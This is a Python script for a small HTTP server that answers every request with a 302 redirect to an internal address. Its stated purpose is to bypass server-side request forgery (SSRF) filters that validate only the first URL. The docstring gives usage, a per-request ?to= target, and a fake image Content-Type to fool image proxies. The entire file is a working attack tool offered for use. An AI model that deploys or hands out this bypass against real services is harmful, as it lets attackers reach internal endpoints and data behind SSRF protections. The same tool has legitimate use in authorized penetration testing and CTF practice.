"""Tiny redirect server for SSRF filters that only check the first URL.

Many SSRF guards resolve the hostname you give them, see a public IP and
allow it, then follow (or hand off) a redirect to an internal address. Run
this on a public host and point the target at it:
    python3 ssrf_redirect_server.py 8000 http://127.0.0.1:5000/internal
Every request gets a 302 to the target. Use ?to=<url> to change it per request.
Content-Type is set to an image type, for image proxies that check it.
"""
import sys
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlsplit

DEFAULT = sys.argv[2] if len(sys.argv) > 2 else "http://127.0.0.1/"


class Redirect(BaseHTTPRequestHandler):
    def _go(self):
        q = parse_qs(urlsplit(self.path).query)
        loc = q.get("to", [DEFAULT])[0]
        print(f"[{self.client_address[0]}] {self.command} {self.path} -> {loc}", flush=True)
        self.send_response(302)
        self.send_header("Location", loc)
        self.send_header("Content-Type", "image/png")
        self.end_headers()

    do_GET = do_HEAD = do_POST = _go

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
    HTTPServer(("0.0.0.0", port), Redirect).serve_forever()
